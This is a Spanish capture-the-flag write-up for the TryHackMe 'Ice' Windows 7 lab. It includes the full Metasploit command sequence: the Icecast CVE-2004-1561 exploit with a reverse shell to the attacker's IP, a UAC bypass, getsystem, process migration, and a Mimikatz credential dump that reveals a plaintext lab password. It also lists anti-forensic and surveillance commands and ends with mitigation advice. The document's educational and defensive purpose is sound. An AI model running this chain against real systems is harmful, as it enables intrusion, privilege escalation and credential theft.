- **Plataforma:** TryHackMe
- **Dificultad:** Fácil
- **SO / Categoría:** Windows 7 / Icecast RCE (CVE-2004-1561) / Bypass de UAC
- **Fecha:** 2026-12-28

---

## 1. Resumen Ejecutivo

**Ice** es una máquina Windows de dificultad fácil en TryHackMe centrada en un **Windows 7 Professional SP1 x64** (`6.1.7601`, equipo `DARK-PC`, grupo de trabajo `WORKGROUP`) con un servidor de streaming **Icecast 2.x** expuesto en `8000/tcp`. El acceso inicial se obtiene explotando la vulnerabilidad **CVE-2004-1561** (*header overwrite*), una corrupción de memoria en el parseo de cabeceras HTTP que permite ejecución remota de código. El *foothold* cae como el usuario local `Dark-PC\Dark`.

La escalada no requiere exploit de kernel: `Dark` es administrador local capado por **UAC**, por lo que se emplea un **bypass de UAC** (`bypassuac_eventvwr`) para obtener un token de integridad alta y, acto seguido, `getsystem` para alcanzar `NT AUTHORITY\SYSTEM`. Finalmente se migra a un proceso x64 estable (`spoolsv.exe`) y se vuelcan credenciales de memoria con **kiwi (Mimikatz)**, recuperando la contraseña en claro de `Dark` gracias a que **wdigest** sigue activo. La máquina presenta firewall y Windows Defender deshabilitados.

---

## 2. Reconocimiento

### Escaneo de Puertos

Barrido inicial en dos fases: descubrimiento de todos los puertos TCP abiertos y posterior enumeración de versiones y scripts por defecto sobre los detectados.

```bash
sudo nmap -p- --open -sS --max-retries 2 --min-rate 2000 -n -Pn 10.128.171.254 -oA nmap/nmap_ports

ports=$(grep -oP '\d+(?=/open)' nmap/nmap_ports.gnmap | paste -sd,)
echo "Puertos detectados: $ports"
[ -n "$ports" ] && sudo nmap -p "$ports" -sCV -n -Pn 10.128.171.254 -oN nmap/nmap_services
```

**Puertos abiertos detectados:**

- `135/tcp` — `msrpc` (Microsoft Windows RPC)
- `139/tcp` — `netbios-ssn`
- `445/tcp` — `microsoft-ds` (Windows 7 Professional 7601 SP1, workgroup `WORKGROUP`)
- `3389/tcp` — `ms-wbt-server` (RDP)
- `5357/tcp` — `http` (Microsoft HTTPAPI httpd 2.0, WSDAPI)
- `8000/tcp` — `http` (**Icecast streaming media server**)
- `49152`, `49153`, `49154`, `49160`, `49183`, `49184/tcp` — `msrpc` (puertos dinámicos RPC)

**Información adicional destacada (`nmap/nmap_services` + host scripts):**

- **SO:** `Windows 7 Professional 7601 Service Pack 1 (6.1)` — CPE `cpe:/o:microsoft:windows_7::sp1:professional`
- **Equipo / Grupo de trabajo:** `DARK-PC` (`WORKGROUP`) — máquina *standalone*, sin dominio.
- **SMB:** firma `message_signing: disabled (dangerous, but default)`; sesión negociada como `guest`.

![Escaneo completo de puertos TCP abiertos con Nmap](_adjuntos/MaquinaICE-NmapPuertos.png)

![Enumeración de servicios y versiones con Nmap](_adjuntos/MaquinaICE-NmapServicios.png)

> **Lectura clave:** `8000/tcp` no forma parte de una instalación base de Windows; es un servicio añadido a propósito y, por tanto, el vector candidato. El bloque SMB/RDP confirma el SO y el nombre del equipo gracias a la propia debilidad de la máquina (firma SMB desactivada y guest permitido).

### Enumeración del Servicio Icecast (8000/tcp)

Nmap identifica el producto (Icecast) pero **no** la versión. Se interroga el servicio por HTTP. El método `HEAD` (`curl -I`) no obtiene respuesta —típico de Icecast antiguo—, por lo que se usa `GET` mostrando cabeceras (`-i`):

```bash
curl -si http://10.128.171.254:8000/ | tee www/icecast_header.txt
```

Respuesta:

```
HTTP/1.0 404 File Not Found
Content-Type: text/html

<b>The source you requested could not be found.</b>
```

Dos huellas: el protocolo `HTTP/1.0` (servicio antiguo) y el mensaje de error característico de Icecast. El servicio **no filtra la versión exacta** ni en `Server:` ni en Nmap. Se comprueban los endpoints propios de Icecast:

```bash
for p in /status.xsl /admin/stats.xml /server_version.xsl /admin/ ; do
  echo "=== $p ==="; curl -s "http://10.128.171.254:8000$p"
done
```

- `/status.xsl` → renderiza la página "Icecast 2 Status" (confirma familia **2.x**, sin número menor).
- `/admin/stats.xml` y `/admin/` → `You need to authenticate`.
- `/server_version.xsl` → no existe.

![Cabecera HTTP del servicio Icecast (curl)](_adjuntos/MaquinaICE-IcecastHeader.png)

![Página de estado /status.xsl](_adjuntos/MaquinaICE-StatusXsl.png)

**Investigación del fallo (cvedetails.com):**

- **CVE:** `CVE-2004-1561` — desbordamiento en el parseo de cabeceras HTTP de Icecast ≤ 2.0.1 (Win32).
- **CVSS v2 base:** `7.5` (7.4 según la fuente).
- **Impact Score:** `6.4`.

![Ficha de CVE-2004-1561 en cvedetails](_adjuntos/MaquinaICE-CVEDetails.png)

---

## 3. Explotación

### Vulnerabilidad Identificada

**CVE-2004-1561 (Icecast *header overwrite*).** Una petición HTTP con más cabeceras de las que el servidor espera (~32) provoca una escritura fuera de límites que sobreescribe un puntero utilizado posteriormente por Icecast. Controlando ese puntero se redirige el flujo de ejecución hacia *shellcode* del atacante → **ejecución remota de código**. No es inyección de comandos, es corrupción de memoria.

### Ejecución del Exploit (Acceso Inicial)

Se emplea el módulo de Metasploit correspondiente (`Rank: Great`, lo que indica alta fiabilidad y bajo riesgo de tumbar el servicio):

```
msfconsole
search CVE-2004-1561
use exploit/windows/http/icecast_header
set RHOSTS 10.128.171.254
set LHOST 192.168.171.107      # IP de tun0 (VPN)
set LPORT 4444
show options
run
```

- `RHOSTS`: objetivo (único required en blanco por defecto).
- `LHOST`: la IP propia en `tun0`, no `eth0`.
- `check` no está soportado en este módulo (exploit de corrupción de memoria): se pasa directo a `run`.

**Resultado:** sesión Meterpreter `1` como `Dark-PC\Dark`.

```
meterpreter > getuid
Server username: Dark-PC\Dark
```

![Configuración y lanzamiento del módulo icecast_header](_adjuntos/MaquinaICE-MsfExploit.png)

![Sesión Meterpreter obtenida como Dark](_adjuntos/MaquinaICE-Foothold.png)

---

## 4. Escalada de Privilegios

### Enumeración Interna

```
meterpreter > sysinfo
meterpreter > getuid        # Dark-PC\Dark  (NO es SYSTEM -> hay escalada)
meterpreter > getprivs
```

- `sysinfo`: Windows 7 x64, Build `7601`. **Meterpreter: `x86/windows`** → sesión de 32 bits sobre SO de 64 (WOW64).
- `getprivs` inicial: solo privilegios de serie (`SeChangeNotify`, `SeShutdown`, `SeTimeZone`...). **No hay privilegios jugosos** → la vía de abuso directo de token está cerrada.

Se lanza el sugeridor de exploits locales:

```
meterpreter > run post/multi/recon/local_exploit_suggester
```

Devuelve varios candidatos. Que aparezcan módulos `bypassuac_*` **confirma que `Dark` es administrador local** (sus privilegios están ocultos por UAC, no ausentes).

![Resultado de local_exploit_suggester](_adjuntos/MaquinaICE-Suggester.png)

### Bypass de UAC

Se elige un **bypass de UAC** en lugar de un exploit de kernel: `Dark` ya es admin, así que no hace falta reventar el núcleo (más estable, sin riesgo de BSOD). El `bypassuac_eventvwr` secuestra una clave del registro que lee `eventvwr.exe`, binario que auto-eleva sin solicitar confirmación de UAC.

```
background
use exploit/windows/local/bypassuac_eventvwr
set SESSION 1
set LHOST 192.168.171.107
run
```

> Nota: `background` es un comando **de dentro de Meterpreter**. Los exploits **locales** operan a través de una sesión existente, de ahí `set SESSION` (frente a los remotos, que usan `RHOSTS`).

Se abre una sesión nueva con token de integridad alta. `getprivs` pasa de 5 a 23 privilegios, incluido `SeTakeOwnershipPrivilege` (toma de posesión de ficheros), `SeDebugPrivilege`, `SeImpersonatePrivilege`, `SeBackupPrivilege`...

<details markdown="1">
<summary>Ver privilegios obtenidos tras el bypass (spoiler)</summary>

![getprivs tras el bypass de UAC](_adjuntos/MaquinaICE-GetprivsDespues.png)
</details>

### Obtención de SYSTEM

Con `SeDebugPrivilege` disponible, el salto a SYSTEM es directo:

```
meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

![getsystem y verificación de NT AUTHORITY\SYSTEM](_adjuntos/MaquinaICE-GetSystem.png)

### Post-Explotación: Saqueo de Credenciales

Para leer la memoria de `lsass.exe` (x64) con kiwi hay que "vivir" en un proceso que cumpla: **x64 + SYSTEM + estable**. Se identifica el servicio de cola de impresión en el `ps`:

```
meterpreter > ps
...
1376  692  spoolsv.exe  x64  0  NT AUTHORITY\SYSTEM  C:\Windows\System32\spoolsv.exe
```

`spoolsv.exe` es ideal: x64, SYSTEM, no crítico y se reinicia solo si se cae.

```
meterpreter > migrate -N spoolsv.exe
meterpreter > getpid          # 1376
meterpreter > getuid          # NT AUTHORITY\SYSTEM
meterpreter > load kiwi
meterpreter > creds_all
```

La contraseña del usuario `Dark` aparece en **texto plano** porque **wdigest** está activo y cachea la credencial descifrada en memoria; además una **tarea programada** ejecuta Icecast como `Dark`, manteniendo su sesión viva aunque el usuario no esté logueado.


<details markdown="1">
<summary>Ver credencial recuperada (spoiler)</summary>

Usuario `Dark` → contraseña en claro: `Password01!`


![Volcado de credenciales con kiwi (creds_all)](_adjuntos/MaquinaICE-Kiwi.png)
</details>


**Otros comandos de post-explotación relevantes (menú `help`):**

| Acción                                    | Comando                              |
| :---------------------------------------- | :----------------------------------- |
| Volcar todos los hashes del sistema       | `hashdump`                           |
| Ver el escritorio remoto en tiempo real   | `screenshare`                        |
| Grabar del micrófono                      | `record_mic`                         |
| Modificar marcas de tiempo (anti-forense) | `timestomp`                          |
| Crear un *golden ticket* (Kerberos)       | `golden_ticket_create`               |
| Habilitar RDP                             | `run post/windows/manage/enable_rdp` |

---

## Síntesis del Vector de Ataque

| # | Fase | Técnica / Hallazgo | Resultado |
| :--- | :--- | :--- | :--- |
| 1 | Reconocimiento | Nmap en dos fases + `curl`/`status.xsl` | `8000/tcp` Icecast 2.x sobre Windows 7 SP1 |
| 2 | Investigación | `searchsploit` + cvedetails | CVE-2004-1561 (*header overwrite*), CVSS 7.5 / Impact 6.4 |
| 3 | Acceso inicial | `exploit/windows/http/icecast_header` | Sesión Meterpreter como `Dark-PC\Dark` |
| 4 | Escalada (UAC) | `bypassuac_eventvwr` (Dark es admin local) | Token de integridad alta (23 privilegios) |
| 5 | Escalada (SYSTEM) | `getsystem` (Named Pipe Impersonation) | `NT AUTHORITY\SYSTEM` |
| 6 | Post / Saqueo | `migrate` a `spoolsv.exe` + `load kiwi` + `creds_all` | Contraseña de `Dark` en claro (`Password01!`) |

---

## 5. Conclusión y Mitigación

- **Fallo principal:** servicio **Icecast 2.x obsoleto** (CVE-2004-1561) expuesto sobre un **Windows 7 SP1 sin soporte**, combinado con una configuración débil: `Dark` es administrador local (UAC *bypasseable*), **wdigest** cachea contraseñas en claro, y el **firewall y Windows Defender están deshabilitados**.

- **Medidas correctivas (por orden de impacto):**
  1. **Actualizar o retirar Icecast:** parchear a una versión ≥ 2.0.2, o eliminar el servicio si no es necesario. Nunca exponer servicios heredados de 2004.
  2. **Migrar del SO obsoleto:** Windows 7 finalizó su soporte el 14 de enero de 2020; reconstruir sobre una versión soportada.
  3. **Desactivar wdigest:** establecer `HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest\UseLogonCredential = 0` (requiere KB2871997 en sistemas antiguos) para impedir el cacheo de contraseñas en claro en `lsass`.
  4. **Principio de menor privilegio:** `Dark` no debería ser administrador local; reducir sus permisos elimina de raíz la vía del bypass de UAC. Reforzar UAC al nivel máximo.
  5. **Reactivar defensas:** habilitar el firewall de Windows y un AV/EDR (Defender). Con Defender activo, `load kiwi`/Mimikatz habría sido detectado al instante.
  6. **Detección (*Blue Team*):** monitorizar lecturas de memoria de `lsass.exe` por procesos no habituales, migraciones a `spoolsv.exe` y peticiones HTTP anómalas con exceso de cabeceras hacia el puerto `8000`.

---

## Anexo: Cómo elegir un buen proceso destino para migrar

Al migrar para interactuar con `lsass`, el objetivo no es memorizar `spoolsv.exe`, sino internalizar los **criterios**. Heurística rápida sobre el `ps`:

1. **Filtra:** `Arch = x64` **y** `User = NT AUTHORITY\SYSTEM`. Lo que no cumpla ambas, fuera.
2. **Descarta los críticos** (si fallan, BSOD): `smss.exe`, `csrss.exe`, `wininit.exe`, `winlogon.exe`, `services.exe`, `lsass.exe`, `lsm.exe`. Son el corazón del SO, no se tocan.
3. **De lo que queda**, elige un **servicio** de larga vida y no crítico. En esta máquina, además de `spoolsv.exe`, habría servido `SearchIndexer.exe` (2448, x64, SYSTEM). No necesitas *el* proceso perfecto, solo **uno** que cumpla los criterios.

**Regla mental:** `x64 + SYSTEM + no crítico + estable`. Con eso nunca te pierdes, exista `spoolsv` o no (p. ej., si el spooler está desactivado tras PrintNightmare).
